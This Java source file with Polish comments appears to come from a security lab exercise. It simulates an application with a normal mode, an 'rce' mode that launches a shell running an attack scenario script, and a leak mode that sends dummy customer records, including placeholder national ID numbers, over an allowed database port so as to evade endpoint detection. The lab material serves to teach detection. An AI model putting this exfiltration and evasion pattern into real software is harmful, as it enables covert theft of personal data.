import java.io.IOException;
import java.net.InetSocketAddress;
import java.net.Socket;
import java.nio.file.Files;
import java.nio.file.Path;

/**
 * Aplikacja z labu 26/07. Tryb „normalny”: czyta konfigurację, pisze log, łączy się z „bazą” (dozwolony port).
 * Tryb „rce”: symuluje zdalne wykonanie kodu — JVM uruchamia powłokę ze scenariuszem ataku (jak po Log4Shell, 26/05).
 * Tryb „wyciek”: dane wypływają przez sam proces JVM na dozwolony port — bez nowych procesów i plików (martwe pole EDR).
 */
public class Aplikacja {
    public static void main(String[] args) throws Exception {
        String tryb = args.length > 0 ? args[0] : "normalny";
        Path log = Path.of("/var/log/sklep.log");
        Files.writeString(log, "start " + tryb + "\n");
        switch (tryb) {
            case "normalny" -> {
                for (int i = 0; i < 3; i++) {
                    Files.readString(Path.of("/app/application.properties"));
                    polacz("10.26.7.20", 5432, "SELECT 1\n".getBytes());
                    Files.writeString(log, "zapytanie " + i + "\n", java.nio.file.StandardOpenOption.APPEND);
                    Thread.sleep(500);
                }
            }
            case "rce" -> {
                Process p = new ProcessBuilder("sh", "/app/scenariusz.sh").inheritIO().start();
                System.out.println("scenariusz zakończony: " + p.waitFor());
            }
            case "wyciek" -> {
                byte[] dane = ("klient;pesel;email\n" + "jan;00000000000;jan@example.com\n".repeat(20000)).getBytes();
                polacz("10.26.7.20", 5432, dane);   // „baza” na dozwolonym porcie, a w rzeczywistości obcy serwer
                System.out.println("wysłano bajtów: " + dane.length);
            }
            default -> throw new IllegalArgumentException(tryb);
        }
    }

    static void polacz(String host, int port, byte[] dane) {
        try (Socket s = new Socket()) {
            s.connect(new InetSocketAddress(host, port), 2000);
            s.getOutputStream().write(dane);
        } catch (IOException e) {
            System.out.println("brak połączenia: " + e.getMessage());
        }
    }
}
